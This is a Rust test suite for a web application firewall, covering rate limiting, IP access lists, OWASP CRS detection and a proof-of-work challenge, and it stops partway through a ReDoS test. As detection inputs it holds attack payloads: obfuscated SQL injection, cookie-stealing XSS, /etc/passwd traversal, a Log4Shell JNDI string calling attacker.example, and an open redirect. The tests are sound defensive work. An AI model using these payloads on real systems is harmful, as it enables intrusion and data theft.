#![forbid(unsafe_code)]

//! Comprehensive unit & integration test suite for `nginora-waf`.

use std::collections::BTreeMap;
use std::error::Error;
use std::future::Future;
use std::net::{IpAddr, Ipv4Addr};
use std::pin::Pin;
use std::sync::Arc;
use std::time::{Duration, Instant};

use ipnet::IpNet;
use nginora_config::{
    AccessRule, DurationSpec, IpBanEntry, JsChallengeConfig, LimitConnZoneConfig,
    LimitReqDirective, LimitReqZoneConfig, LocationConfig, NginoraConfig, OnBodyLimit,
    RateLimitBackendConfig, RateSpec, RuntimeOverlay, SecretString, ServerConfig, SizeBytes,
    WafConfig, WafMode, WafRuleset,
};
use nginora_waf::{
    AccessControlList, AccessDecision, AsnAcl, AsnDecision, AsnRangeEntry, BanDecision,
    BodyGateDecision, CHALLENGE_VERIFY_PATH, CLEARANCE_COOKIE_NAME, ConnLimiter, CrsRuleSet,
    CrsSeverity, CustomRuleSpec, DistributedRateLimitClient, FloodDecision, FloodDetectorConfig,
    GcraDecision, GcraTable, IpBanTable, JsChallengeEngine, OwnedVerifyChallengeInput,
    RateLimitZoneRegistry, RealIpResolver, RequestInspectionInput, RuleCategory, RuleTargets,
    Stage1Input, Stage1Reject, Stage2Input, VerifyChallengeOutcome, VolumetricFloodDetector,
    WafAction, WafEngine, WafError, inspect_body_gate, solve_pow, validate_decompressed_body,
};

type TestResult = Result<(), Box<dyn Error>>;

#[test]
fn real_ip_trust_and_anti_spoofing() -> TestResult {
    let resolver = RealIpResolver::compile(
        &[
            "10.0.0.0/8".to_owned(),
            "192.168.1.1".to_owned(),
            "unix:".to_owned(),
        ],
        Some("X-Forwarded-For"),
        true,
    )?;

    // 1. Untrusted external peer trying to spoof X-Forwarded-For MUST be ignored!
    let untrusted_peer: IpAddr = "198.51.100.77".parse()?;
    let resolved = resolver.resolve(untrusted_peer, false, None, Some("1.1.1.1, 8.8.8.8"));
    assert_eq!(resolved, untrusted_peer);

    // 2. Trusted proxy chain with `real_ip_recursive on;` strips trusted hops right-to-left.
    let trusted_peer: IpAddr = "10.0.5.9".parse()?;
    let real_client: IpAddr = "203.0.113.42".parse()?;
    let resolved_chain = resolver.resolve(
        trusted_peer,
        false,
        None,
        Some("127.0.0.1, 203.0.113.42, 10.0.1.2, 192.168.1.1"),
    );
    assert_eq!(resolved_chain, real_client);

    // 3. All hops trusted -> returns leftmost hop (Nginx `real_ip_recursive on` parity).
    let leftmost_trusted: IpAddr = "10.1.1.1".parse()?;
    let resolved_all_trusted =
        resolver.resolve(trusted_peer, false, None, Some("10.1.1.1, 10.2.2.2"));
    assert_eq!(resolved_all_trusted, leftmost_trusted);

    // 4. Non-recursive mode takes rightmost hop immediately.
    let non_rec =
        RealIpResolver::compile(&["10.0.0.0/8".to_owned()], Some("X-Forwarded-For"), false)?;
    let hop: IpAddr = "10.2.2.2".parse()?;
    assert_eq!(
        non_rec.resolve(trusted_peer, false, None, Some("203.0.113.42, 10.2.2.2")),
        hop
    );

    // 5. PROXY protocol extraction only when peer is trusted.
    let pp_resolver =
        RealIpResolver::compile(&["10.0.0.0/8".to_owned()], Some("proxy_protocol"), false)?;
    assert_eq!(
        pp_resolver.resolve(trusted_peer, false, Some(real_client), None),
        real_client
    );
    assert_eq!(
        pp_resolver.resolve(untrusted_peer, false, Some(real_client), None),
        untrusted_peer
    );

    Ok(())
}

#[test]
fn ip_cidr_acl_declaration_order_ipv4_mapped_ipv6_and_ttl_bans() -> TestResult {
    // Nginx first-match-wins declaration order:
    // allow 10.0.1.5/32;
    // deny  10.0.0.0/8;
    // deny  2001:db8:bad::/48;
    // allow all;
    let acl = AccessControlList::compile(&[
        AccessRule::Allow("10.0.1.5".to_owned()),
        AccessRule::Deny("10.0.0.0/8".to_owned()),
        AccessRule::Deny("2001:db8:bad::/48".to_owned()),
        AccessRule::Allow("all".to_owned()),
    ])?;

    assert_eq!(acl.check("10.0.1.5".parse()?), AccessDecision::Allow);
    assert_eq!(acl.check("10.0.1.6".parse()?), AccessDecision::Deny);
    assert_eq!(acl.check("198.51.100.10".parse()?), AccessDecision::Allow);
    assert_eq!(acl.check("2001:db8:bad::1".parse()?), AccessDecision::Deny);
    assert_eq!(
        acl.check("2001:db8:cafe::1".parse()?),
        AccessDecision::Allow
    );

    // Dual-stack IPv4-mapped IPv6 bypass guard (`::ffff:10.0.1.6` MUST match `10.0.0.0/8`!)
    assert_eq!(acl.check("::ffff:10.0.1.6".parse()?), AccessDecision::Deny);
    assert_eq!(acl.check("::ffff:10.0.1.5".parse()?), AccessDecision::Allow);

    // Dynamic IpBanTable inline monotonic & Unix TTL pruning
    let t0 = Instant::now();
    let u0 = 1_700_000_000_u64;
    let ban = IpBanEntry {
        cidr: "203.0.113.0/24".parse::<IpNet>()?,
        expires_at_unix: Some(u0 + 60),
        reason: "credential-stuffing".to_owned(),
        created_by: "uds:uid=1000".to_owned(),
    };
    let table = IpBanTable::compile_at([&ban], t0, u0);
    let banned_ip: IpAddr = "203.0.113.88".parse()?;

    assert!(matches!(
        table.check_at(banned_ip, t0 + Duration::from_secs(30), u0 + 30),
        BanDecision::Banned { .. }
    ));
    // Once monotonic Instant reaches 60s, ban expires inline with zero stale enforcement!
    assert_eq!(
        table.check_at(banned_ip, t0 + Duration::from_secs(60), u0 + 30),
        BanDecision::Allowed
    );

    // ASN & Country ACL
    let asn_acl = AsnAcl::compile(
        &[
            AsnRangeEntry {
                cidr: "198.51.100.0/24".parse()?,
                asn: 64500,
                country_code: Some(*b"US"),
            },
            AsnRangeEntry {
                cidr: "198.51.100.128/25".parse()?,
                asn: 64599,
                country_code: Some(*b"KP"),
            },
        ],
        [64599],
        None,
        [],
    );
    // Longest prefix `/25` overrides `/24` and blocks ASN 64599.
    assert_eq!(
        asn_acl.check("198.51.100.200".parse()?),
        AsnDecision::DenyAsn(64599)
    );
    match asn_acl.check("198.51.100.10".parse()?) {
        AsnDecision::Allow(Some(meta)) => {
            assert_eq!(meta.asn, 64500);
            assert_eq!(meta.country_str(), Some("US"));
        }
        other => return Err(format!("unexpected ASN decision: {other:?}").into()),
    }

    Ok(())
}

#[test]
fn gcra_exact_rate_limiter_burst_delay_nodelay_dryrun_and_bounded_memory() -> TestResult {
    let t0 = Instant::now();
    let zone_cfg = LimitReqZoneConfig {
        name: "api_rl".to_owned(),
        key: "$binary_remote_addr".to_owned(),
        memory_size: SizeBytes(64 * 1024),
        rate: RateSpec {
            requests: 10,
            period: DurationSpec::from_secs(1), // T = 100ms
        },
    };
    let table = GcraTable::new_at(&zone_cfg, t0);

    // 1. `burst=3 nodelay`: 1 steady + 3 burst = 4 requests at t0 with 0 sleep; 5th rejected!
    let nodelay_dir = LimitReqDirective {
        zone: "api_rl".to_owned(),
        burst: 3,
        nodelay: true,
        delay: None,
        dry_run: false,
    };
    for expected_rem in (0..=3).rev() {
        assert_eq!(
            table.check_at("192.0.2.1", &nodelay_dir, 429, t0),
            GcraDecision::Allow {
                sleep: Duration::ZERO,
                remaining_burst: expected_rem,
            }
        );
    }
    assert_eq!(
        table.check_at("192.0.2.1", &nodelay_dir, 429, t0),
        GcraDecision::Rejected {
            retry_after: Duration::from_millis(100),
            status: 429,
        }
    );
    // At t0 + 100ms, exactly 1 slot has recovered!
    assert!(
        table
            .check_at(
                "192.0.2.1",
                &nodelay_dir,
                429,
                t0 + Duration::from_millis(100)
            )
            .is_allowed()
    );

    // 2. `burst=4 delay=2`: first 3 requests (excess 0, 100ms, 200ms) have 0 sleep;
    // 4th sleeps 100ms; 5th sleeps 200ms; 6th rejects!
    let delay_dir = LimitReqDirective {
        zone: "api_rl".to_owned(),
        burst: 4,
        nodelay: false,
        delay: Some(2),
        dry_run: false,
    };
    let expected_sleeps_ms = [0_u64, 0, 0, 100, 200];
    for ms in expected_sleeps_ms {
        match table.check_at("192.0.2.2", &delay_dir, 503, t0) {
            GcraDecision::Allow { sleep, .. } => {
                assert_eq!(sleep, Duration::from_millis(ms));
            }
            other => return Err(format!("expected Allow, got {other:?}").into()),
        }
    }
    assert!(matches!(
        table.check_at("192.0.2.2", &delay_dir, 503, t0),
        GcraDecision::Rejected { status: 503, .. }
    ));

    // 3. `dry_run = true` on exhausted key reports `DryRunWouldReject` without blocking.
    let dry_dir = LimitReqDirective {
        dry_run: true,
        ..delay_dir.clone()
    };
    assert!(matches!(
        table.check_at("192.0.2.2", &dry_dir, 503, t0),
        GcraDecision::DryRunWouldReject { status: 503, .. }
    ));

    // 4. Empty key `""` bypasses rate limiting (Nginx `map` allowlist).
    assert!(table.check_at("", &nodelay_dir, 429, t0).is_allowed());

    // 5. Adversarial 20,000 spoofed botnet IPs against fixed 64KiB (4,096-slot) table:
    // O(1) set-associative eviction, zero heap growth, zero panics.
    for i in 0..20_000_u32 {
        let ip = Ipv4Addr::from(0x0b00_0000_u32.saturating_add(i)).to_string();
        let _ = table.check_at(&ip, &nodelay_dir, 429, t0);
    }

    Ok(())
}

struct FailingDistributedMock;

impl DistributedRateLimitClient for FailingDistributedMock {
    fn eval_gcra<'a>(
        &'a self,
        _namespaced_key: &'a str,
        _emission_interval: Duration,
        _directive: &'a LimitReqDirective,
        _reject_status: u16,
    ) -> Pin<Box<dyn Future<Output = Result<GcraDecision, WafError>> + Send + 'a>> {
        Box::pin(async { Err(WafError::Compilation("simulated redis outage".to_owned())) })
    }
}

#[tokio::test]
async fn distributed_rate_limit_fail_open_and_fail_closed() -> TestResult {
    let mut zones = BTreeMap::new();
    zones.insert(
        "z".to_owned(),
        LimitReqZoneConfig {
            name: "z".to_owned(),
            key: "$binary_remote_addr".to_owned(),
            memory_size: SizeBytes(64 * 1024),
            rate: RateSpec {
                requests: 1,
                period: DurationSpec::from_secs(1),
            },
        },
    );
    let dir = LimitReqDirective {
        zone: "z".to_owned(),
        burst: 0,
        nodelay: true,
        delay: None,
        dry_run: false,
    };

    // fail_open = true -> seamlessly falls back to local exact GcraTable (1st allowed, 2nd 429!)
    let reg_open = RateLimitZoneRegistry::compile(
        &zones,
        429,
        Some(RateLimitBackendConfig {
            url: SecretString::new("redis://:secret@127.0.0.1:6379/0"),
            prefix: "nginora:rl:".to_owned(),
            timeout: DurationSpec::from_millis(10),
            fail_open: true,
        }),
        None,
    )
    .with_distributed_client(Arc::new(FailingDistributedMock));

    assert!(
        reg_open
            .check_one_async(&dir, "198.51.100.1")
            .await
            .is_allowed()
    );
    assert!(
        !reg_open
            .check_one_async(&dir, "198.51.100.1")
            .await
            .is_allowed()
    );

    // fail_open = false -> fails closed immediately on Redis error!
    let reg_closed = RateLimitZoneRegistry::compile(
        &zones,
        503,
        Some(RateLimitBackendConfig {
            url: SecretString::new("redis://:secret@127.0.0.1:6379/0"),
            prefix: "nginora:rl:".to_owned(),
            timeout: DurationSpec::from_millis(10),
            fail_open: false,
        }),
        None,
    )
    .with_distributed_client(Arc::new(FailingDistributedMock));

    assert_eq!(
        reg_closed.check_one_async(&dir, "198.51.100.2").await,
        GcraDecision::Rejected {
            retry_after: Duration::from_secs(1),
            status: 503,
        }
    );

    Ok(())
}

#[test]
fn conn_limiter_raii_drop_and_pingora_limits_cms_flood() -> TestResult {
    let limiter = Arc::new(ConnLimiter::new(&LimitConnZoneConfig {
        name: "perip".to_owned(),
        key: "$binary_remote_addr".to_owned(),
        memory_size: SizeBytes(64 * 1024),
    }));

    let g1 = limiter
        .try_acquire("203.0.113.5", 2)
        .map_err(|c| format!("g1 failed at {c}"))?;
    let g2 = limiter
        .try_acquire("203.0.113.5", 2)
        .map_err(|c| format!("g2 failed at {c}"))?;
    assert_eq!(limiter.active_count("203.0.113.5"), 2);

    // 3rd concurrent connection MUST fail!
    assert!(limiter.try_acquire("203.0.113.5", 2).is_err());

    // Dropping g1 immediately frees 1 connection slot via single-word atomic CAS!
    drop(g1);
    assert_eq!(limiter.active_count("203.0.113.5"), 1);
    let g3 = limiter
        .try_acquire("203.0.113.5", 2)
        .map_err(|c| format!("g3 failed at {c}"))?;
    drop(g2);
    drop(g3);
    assert_eq!(limiter.active_count("203.0.113.5"), 0);

    // `pingora-limits` Count-Min Sketch flood detector
    let detector = VolumetricFloodDetector::new(FloodDetectorConfig {
        window: Duration::from_secs(1),
        max_rps_per_ip: 100.0,
        max_inflight_per_ip: 2,
        extreme_drop_multiplier: 3.0,
    });
    let ip: IpAddr = "198.51.100.9".parse()?;
    let fg1 = match detector.check_ip(ip) {
        FloodDecision::Allow { guard, .. } => guard,
        other => return Err(format!("expected Allow, got {other:?}").into()),
    };
    let fg2 = match detector.check_ip(ip) {
        FloodDecision::Allow { guard, .. } => guard,
        other => return Err(format!("expected Allow, got {other:?}").into()),
    };
    // 3rd concurrent in-flight request trips CMS Inflight threshold!
    assert!(matches!(
        detector.check_ip(ip),
        FloodDecision::FloodDetected { .. }
    ));
    drop(fg1);
    drop(fg2);
    // Recovers as soon as in-flight guards drop.
    assert!(matches!(detector.check_ip(ip), FloodDecision::Allow { .. }));

    Ok(())
}

#[test]
fn owasp_crs_sqli_xss_lfi_rce_scanner_paranoia_and_exclusions() -> TestResult {
    let crs_core = CrsRuleSet::compile(&WafRuleset::CrsCore, &[], &[])?;

    // 1. Clean legitimate REST API payload passes Aho-Corasick pre-filter with 0 score!
    let clean = RequestInspectionInput {
        method: "POST",
        uri: "/api/v1/orders",
        query: Some("page=1&limit=25"),
        host: Some("api.example.com"),
        user_agent: Some("Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5)"),
        cookies: Some("session_id=abc123xyz"),
        extra_headers: &[("Accept", "application/json")],
        content_length: Some(42),
        body: Some(br#"{"product_id":"SKU-9981","quantity":2,"note":"select delivery window"}"#),
        body_truncated: false,
    };
    let eval_clean = crs_core.evaluate(&clean, 5);
    assert_eq!(eval_clean.total_score, 0);
    assert!(!eval_clean.threshold_exceeded);

    // 2. Obfuscated SQLi (`UN/**/ION/*comment*/SEL/**/ECT` + double URL encoding `%2527`)
    let sqli_obf = RequestInspectionInput {
        query: Some(
            "id=1%2527+UN%2f%2a%2a%2fION%2f%2abypass%2a%2fALL+SEL%2f%2a%2a%2fECT+username,password+FROM+users--",
        ),
        ..clean.clone()
    };
    let eval_sqli = crs_core.evaluate(&sqli_obf, 5);
    assert!(eval_sqli.threshold_exceeded);
    assert!(eval_sqli.matches.iter().any(|m| m.rule_id == 942_100));

    // 3. HTML-entity encoded XSS (`&lt;script&gt;alert(1)&lt;/script&gt;`)
    let xss = RequestInspectionInput {
        body: Some(br#"{"bio":"&lt;script&gt;alert(document.cookie)&lt;/script&gt;"}"#),
        ..clean.clone()
    };
    let eval_xss = crs_core.evaluate(&xss, 5);
    assert!(eval_xss.threshold_exceeded);
    assert!(eval_xss.matches.iter().any(|m| m.rule_id == 941_100));

    // 4. Double-encoded LFI (`%252e%252e%252fetc/passwd`)
    let lfi = RequestInspectionInput {
        uri: "/download/%252e%252e%252f%252e%252e%252fetc/passwd",
        ..clean.clone()
    };
    let eval_lfi = crs_core.evaluate(&lfi, 5);
    assert!(eval_lfi.threshold_exceeded);
    assert!(eval_lfi.matches.iter().any(|m| m.rule_id == 930_100));
    assert!(eval_lfi.matches.iter().any(|m| m.rule_id == 930_120));

    // 5. Log4Shell / JNDI RCE in User-Agent header
    let rce = RequestInspectionInput {
        user_agent: Some("${jndi:ldap://attacker.example/Exploit}"),
        ..clean.clone()
    };
    let eval_rce = crs_core.evaluate(&rce, 5);
    assert!(eval_rce.threshold_exceeded);
    assert!(eval_rce.matches.iter().any(|m| m.rule_id == 932_130));

    // 6. Automated scanner User-Agent & `/.env` probe
    let scanner = RequestInspectionInput {
        uri: "/.env",
        user_agent: Some("sqlmap/1.8.2#stable (https://sqlmap.org)"),
        ..clean.clone()
    };
    let eval_scan = crs_core.evaluate(&scanner, 5);
    assert!(eval_scan.matches.iter().any(|m| m.rule_id == 913_100));
    assert!(eval_scan.matches.iter().any(|m| m.rule_id == 913_110));

    // 7. Rule exclusion (`exclude_rule 942100;`)
    let crs_excluded = CrsRuleSet::compile(&WafRuleset::CrsCore, &[942_100], &[])?;
    let only_union = RequestInspectionInput {
        query: Some("q=union+select+1"),
        body: None,
        content_length: None,
        method: "GET",
        ..clean.clone()
    };
    let eval_excl = crs_excluded.evaluate(&only_union, 5);
    assert!(!eval_excl.matches.iter().any(|m| m.rule_id == 942_100));

    // 8. Paranoia Level 4 (`crs_strict`) catches aggressive heuristics skipped by PL2 (`crs_core`)
    let crs_strict = CrsRuleSet::compile(&WafRuleset::CrsStrict, &[], &[])?;
    let pl3_probe = RequestInspectionInput {
        method: "GET",
        host: Some("198.51.100.5:8080"),
        query: Some("tpl=<img src=a>&raw=char(65)"),
        body: None,
        content_length: None,
        ..clean
    };
    assert_eq!(crs_core.evaluate(&pl3_probe, 5).total_score, 0);
    let strict_eval = crs_strict.evaluate(&pl3_probe, 5);
    assert!(strict_eval.threshold_exceeded);
    assert!(strict_eval.matches.iter().any(|m| m.rule_id == 920_350));
    assert!(strict_eval.matches.iter().any(|m| m.rule_id == 941_320));
    assert!(strict_eval.matches.iter().any(|m| m.rule_id == 942_430));

    Ok(())
}

#[test]
fn mime_method_body_gate_and_zip_bomb_guard() {
    let mut cfg = WafConfig {
        mode: WafMode::Block,
        mode_explicit: true,
        ruleset: WafRuleset::CrsCore,
        anomaly_threshold: 5,
        inspect_body_limit: SizeBytes(1024),
        on_body_limit: OnBodyLimit::InspectPrefix,
        allow_compressed_request_body: false,
        exclude_rules: Vec::new(),
        js_challenge: None,
    };

    // Bodyless GET (no Content-Length / no TE) & binary media uploads bypass early body buffering!
    assert_eq!(
        inspect_body_gate(&cfg, "GET", Some("application/json"), None, None),
        BodyGateDecision::SkipZeroCopy
    );
    assert_eq!(
        inspect_body_gate(&cfg, "POST", Some("image/webp"), None, Some(500)),
        BodyGateDecision::SkipZeroCopy
    );
    // Multipart form-data IS now inspected up to `buffer_limit` (`NGN-SEC-009`).
    assert_eq!(
        inspect_body_gate(
            &cfg,
            "POST",
            Some("multipart/form-data; boundary=---abc"),
            None,
            Some(500)
        ),
        BodyGateDecision::InspectPlaintext {
            buffer_limit: 1024,
            known_truncated: false,
            on_body_limit: OnBodyLimit::InspectPrefix,
        }
    );

    // JSON POST within limit -> InspectPlaintext
    assert_eq!(
        inspect_body_gate(
            &cfg,
            "POST",
            Some("application/json; charset=utf-8"),
            None,
            Some(512)
        ),
        BodyGateDecision::InspectPlaintext {
            buffer_limit: 1024,
            known_truncated: false,
            on_body_limit: OnBodyLimit::InspectPrefix,
        }
    );

    // Oversized JSON POST -> truncated prefix vs 413 rejection
    assert_eq!(
        inspect_body_gate(&cfg, "POST", Some("application/json"), None, Some(4096)),
        BodyGateDecision::InspectPlaintext {
            buffer_limit: 1024,
            known_truncated: true,
            on_body_limit: OnBodyLimit::InspectPrefix,
        }
    );
    cfg.on_body_limit = OnBodyLimit::Reject413;
    assert_eq!(
        inspect_body_gate(&cfg, "POST", Some("application/json"), None, Some(4096)),
        BodyGateDecision::RejectPayloadTooLarge413
    );

    // Compressed body evasion guard (`415` when `allow_compressed_request_body off;`)
    cfg.on_body_limit = OnBodyLimit::InspectPrefix;
    assert_eq!(
        inspect_body_gate(
            &cfg,
            "POST",
            Some("application/json"),
            Some("gzip"),
            Some(200)
        ),
        BodyGateDecision::RejectUnsupportedMediaType415
    );
    cfg.allow_compressed_request_body = true;
    assert!(matches!(
        inspect_body_gate(
            &cfg,
            "POST",
            Some("application/json"),
            Some("gzip"),
            Some(200)
        ),
        BodyGateDecision::InspectCompressed {
            max_decompression_ratio: 10,
            ..
        }
    ));

    // > 10:1 zip-bomb decompression ratio rejected with 400 Bad Request
    let expanded = vec![b'a'; 1_001];
    assert_eq!(
        validate_decompressed_body(100, &expanded, 4096, OnBodyLimit::InspectPrefix),
        Err(400)
    );
    let safe_slice = expanded.get(..900).unwrap_or(&[]);
    assert!(validate_decompressed_body(100, safe_slice, 4096, OnBodyLimit::InspectPrefix).is_ok());
}

#[test]
fn stateless_hmac_js_pow_challenge_replay_and_open_redirect() -> TestResult {
    let js_cfg = JsChallengeConfig {
        difficulty: 8, // ~256 SHA-256 hashes (< 1ms in tests)
        cookie_ttl: DurationSpec::from_secs(1800),
        secret_file: None,
        secret: Some(SecretString::new("super-secret-waf-hmac-key-do-not-leak")),
    };
    let engine = JsChallengeEngine::compile(&js_cfg, None)?;

    // Secret MUST be redacted in Debug output!
    let dbg = format!("{engine:?}");
    assert!(dbg.contains("[REDACTED]"));
    assert!(!dbg.contains("super-secret-waf-hmac-key-do-not-leak"));

    let client_ip: IpAddr = "203.0.113.7".parse()?;
    let ua = "Mozilla/5.0 TestBrowser";
    let now = 1_710_000_000_u64;

    let page = engine.generate_challenge_at(client_ip, "/dashboard?tab=security", 503, now);
    assert_eq!(page.status, 503);
    assert!(page.html.len() < 4096);
    assert!(page.html.contains(CHALLENGE_VERIFY_PATH));

    let Some(solution_nonce) = solve_pow(&page.challenge_token, 8, 500_000) else {
        return Err("failed to solve difficulty-8 PoW within 500k iterations".into());
    };

    // Open-redirect attack on `return_to` MUST be rejected before redeeming nonce!
    let evil_redirect = OwnedVerifyChallengeInput {
        challenge_token: page.challenge_token.clone(),
        solution_nonce: solution_nonce.clone(),
        return_to: "//evil.attacker.example/phish".to_owned(),
    };
    assert_eq!(
        engine.verify_submission_at(&evil_redirect, client_ip, ua, true, now + 1),
        VerifyChallengeOutcome::InvalidReturnTo
    );

    // Valid submission succeeds with 303 + HttpOnly; Secure; SameSite=Lax cookie
    let valid_sub = OwnedVerifyChallengeInput {
        challenge_token: page.challenge_token.clone(),
        solution_nonce: solution_nonce.clone(),
        return_to: "/dashboard?tab=security".to_owned(),
    };
    let cookie_val = match engine.verify_submission_at(&valid_sub, client_ip, ua, true, now + 1) {
        VerifyChallengeOutcome::Verified {
            status,
            redirect_location,
            set_cookie_header,
            cookie_value,
        } => {
            assert_eq!(status, 303);
            assert_eq!(redirect_location, "/dashboard?tab=security");
            assert!(set_cookie_header.contains("HttpOnly;"));
            assert!(set_cookie_header.contains("Secure;"));
            assert!(set_cookie_header.contains("SameSite=Lax"));
            cookie_value
        }
        other => return Err(format!("expected Verified, got {other:?}").into()),
    };

    // Replaying the exact same solved token MUST be rejected by lock-free NonceReplayCache!
    assert_eq!(
        engine.verify_submission_at(&valid_sub, client_ip, ua, true, now + 2),
        VerifyChallengeOutcome::ReplayDetected
    );

    // Clearance cookie validates ONLY for matching IP + User-Agent + within TTL
    let cookie_hdr = format!("theme=dark; {CLEARANCE_COOKIE_NAME}={cookie_val}");
    assert!(engine.has_valid_clearance_cookie_at(Some(&cookie_hdr), client_ip, Some(ua), now + 60));
    assert!(!engine.has_valid_clearance_cookie_at(
        Some(&cookie_hdr),
        "203.0.113.8".parse()?,
        Some(ua),
        now + 60
    ));
    assert!(!engine.has_valid_clearance_cookie_at(
        Some(&cookie_hdr),
        client_ip,
        Some("curl/8.0"),
        now + 60
    ));
    assert!(!engine.has_valid_clearance_cookie_at(
        Some(&cookie_hdr),
        client_ip,
        Some(ua),
        now + 1801
    ));

    Ok(())
}

#[test]
fn two_stage_waf_engine_pipeline_and_tier1_reload_zone_preservation() -> TestResult {
    let mut cfg = NginoraConfig::default();
    cfg.http.set_real_ip_from = vec!["10.0.0.0/8".to_owned()];
    cfg.http.real_ip_header = Some("X-Forwarded-For".to_owned());
    cfg.http.limit_req_status = 429;
    cfg.http.limit_req_zones.insert(
        "login_rl".to_owned(),
        LimitReqZoneConfig {
            name: "login_rl".to_owned(),
            key: "$binary_remote_addr".to_owned(),
            memory_size: SizeBytes(64 * 1024),
            rate: RateSpec {
                requests: 1,
                period: DurationSpec::from_secs(60),
            },
        },
    );
    cfg.http.waf = Some(WafConfig {
        mode: WafMode::Block,
        ruleset: WafRuleset::CrsCore,
        anomaly_threshold: 5,
        ..WafConfig::default()
    });

    let mut loc = LocationConfig {
        pattern: "/login".to_owned(),
        limit_reqs: vec![LimitReqDirective {
            zone: "login_rl".to_owned(),
            burst: 0,
            nodelay: true,
            delay: None,
            dry_run: false,
        }],
        ..LocationConfig::default()
    };
    let chal_loc = LocationConfig {
        pattern: "/app".to_owned(),
        waf: Some(WafConfig {
            mode: WafMode::Challenge,
            js_challenge: Some(JsChallengeConfig {
                difficulty: 4,
                cookie_ttl: DurationSpec::from_secs(600),
                secret_file: None,
                secret: Some(SecretString::new("app-challenge-secret")),
            }),
            ..WafConfig::default()
        }),
        ..LocationConfig::default()
    };
    cfg.http.servers.push(ServerConfig {
        server_names: vec!["example.com".to_owned()],
        locations: vec![loc.clone(), chal_loc],
        ..ServerConfig::default()
    });

    let mut overlay = RuntimeOverlay::default();
    overlay.ip_bans.insert(
        "198.51.100.66/32".to_owned(),
        IpBanEntry {
            cidr: "198.51.100.66/32".parse()?,
            expires_at_unix: None,
            reason: "known-bot".to_owned(),
            created_by: "admin".to_owned(),
        },
    );

    let engine1 = WafEngine::compile(&cfg, &overlay, None)?;

    // Stage 1: Banned IP behind trusted LB proxy (`10.0.0.2`) is caught immediately!
    let s1_banned = engine1.evaluate_stage1(&Stage1Input {
        peer_ip: "10.0.0.2".parse()?,
        is_unix_peer: false,
        proxy_protocol_ip: None,
        real_ip_header_value: Some("198.51.100.66"),
    });
    assert!(matches!(
        s1_banned.early_reject,
        Some(Stage1Reject::IpBanned { status: 403, .. })
    ));

    // Stage 1 + Stage 2: Clean first request to `/login` passes; 2nd is rate-limited 429;
    // AND Tier-1 soft reload (`engine2`) MUST preserve the exhausted `login_rl` GCRA table!
    let s1_ok = engine1.evaluate_stage1(&Stage1Input {
        peer_ip: "10.0.0.2".parse()?,
        is_unix_peer: false,
        proxy_protocol_ip: None,
        real_ip_header_value: Some("203.0.113.19"),
    });
    assert!(s1_ok.early_reject.is_none());

    let login_pol = engine1.policy_for(0, Some(0));
    let clean_req = RequestInspectionInput {
        method: "POST",
        uri: "/login",
        host: Some("example.com"),
        user_agent: Some("Mozilla/5.0"),
        body: Some(br#"{"user":"alice"}"#),
        ..RequestInspectionInput::default()
    };
    let s2_first = engine1.evaluate_stage2(
        login_pol,
        &Stage2Input {
            client_ip: s1_ok.client_ip,
            custom_zone_keys: &[],
            request: clean_req.clone(),
        },
    );
    assert_eq!(s2_first.action, WafAction::Allow);

    // Mutate an unrelated location pattern to simulate a Tier-1 vhost edit and recompile with `prev: Some(&engine1)`.
    loc.pattern = "/login-v2".to_owned();
    if let Some(srv) = cfg.http.servers.first_mut() {
        if let Some(first_loc) = srv.locations.first_mut() {
            *first_loc = loc;
        }
    }
    let engine2 = WafEngine::compile(&cfg, &overlay, Some(&engine1))?;
    let login_pol2 = engine2.policy_for(0, Some(0));
    let s2_after_reload = engine2.evaluate_stage2(
        login_pol2,
        &Stage2Input {
            client_ip: s1_ok.client_ip,
            custom_zone_keys: &[],
            request: clean_req,
        },
    );
    assert_eq!(s2_after_reload.action, WafAction::RateLimit);
    assert_eq!(s2_after_reload.http_status, 429);

    // Browser Challenge flow on `/app` -> solve PoW -> clearance cookie -> SQLi still blocked 403!
    let app_pol = engine2.policy_for(0, Some(1));
    let browser_ip: IpAddr = "203.0.113.55".parse()?;
    let s2_chal = engine2.evaluate_stage2(
        app_pol,
        &Stage2Input {
            client_ip: browser_ip,
            custom_zone_keys: &[],
            request: RequestInspectionInput {
                method: "GET",
                uri: "/app",
                host: Some("example.com"),
                user_agent: Some("Mozilla/5.0"),
                ..RequestInspectionInput::default()
            },
        },
    );
    assert_eq!(s2_chal.action, WafAction::Challenge);
    let Some(page) = s2_chal.challenge_page else {
        return Err("missing challenge_page".into());
    };
    let Some(sol) = solve_pow(&page.challenge_token, page.difficulty, 100_000) else {
        return Err("failed solving difficulty-4 PoW".into());
    };
    let form_body = format!(
        "challenge_token={}&solution_nonce={sol}&return_to=%2Fapp",
        page.challenge_token
    );
    let cookie_val = match engine2.verify_challenge_callback_for_host(
        app_pol,
        browser_ip,
        Some("example.com"),
        Some("Mozilla/5.0"),
        form_body.as_bytes(),
        true,
    ) {
        VerifyChallengeOutcome::Verified { cookie_value, .. } => cookie_value,
        other => return Err(format!("verify callback failed: {other:?}").into()),
    };

    let cookie_hdr = format!("{CLEARANCE_COOKIE_NAME}={cookie_val}");
    // Cleared browser normal GET -> Allow!
    let s2_cleared = engine2.evaluate_stage2(
        app_pol,
        &Stage2Input {
            client_ip: browser_ip,
            custom_zone_keys: &[],
            request: RequestInspectionInput {
                method: "GET",
                uri: "/app",
                host: Some("example.com"),
                user_agent: Some("Mozilla/5.0"),
                cookies: Some(&cookie_hdr),
                ..RequestInspectionInput::default()
            },
        },
    );
    assert_eq!(s2_cleared.action, WafAction::Allow);

    // Cleared browser sending SQLi -> MUST STILL BE BLOCKED (`403`)!
    let s2_cleared_sqli = engine2.evaluate_stage2(
        app_pol,
        &Stage2Input {
            client_ip: browser_ip,
            custom_zone_keys: &[],
            request: RequestInspectionInput {
                method: "GET",
                uri: "/app",
                query: Some("id=1'+OR+'1'='1"),
                host: Some("example.com"),
                user_agent: Some("Mozilla/5.0"),
                cookies: Some(&cookie_hdr),
                ..RequestInspectionInput::default()
            },
        },
    );
    assert_eq!(s2_cleared_sqli.action, WafAction::Block);
    assert_eq!(s2_cleared_sqli.http_status, 403);

    let report = engine2.status_report(1_710_000_000);
    assert_eq!(report.active_ban_count, 1);
    assert!(report.rule_hits.contains_key(&942_110));

    Ok(())
}

#[test]
fn redos_linear_time_adversarial_payload_bound() -> TestResult {
    let crs_strict = CrsRuleSet::compile(&WafRuleset::CrsStrict, &[], &[])?;

    // Classic pathological backtracking inputs ("<script" + 64KiB of 'a' without '>',
    // "union " + 64KiB of spaces + "x", repeated "' or " chains) MUST run in linear O(n) time.
    let adversarial_body = format!(
        "<script {} union {} ' or {} ${{{}",
        "a".repeat(32_768),
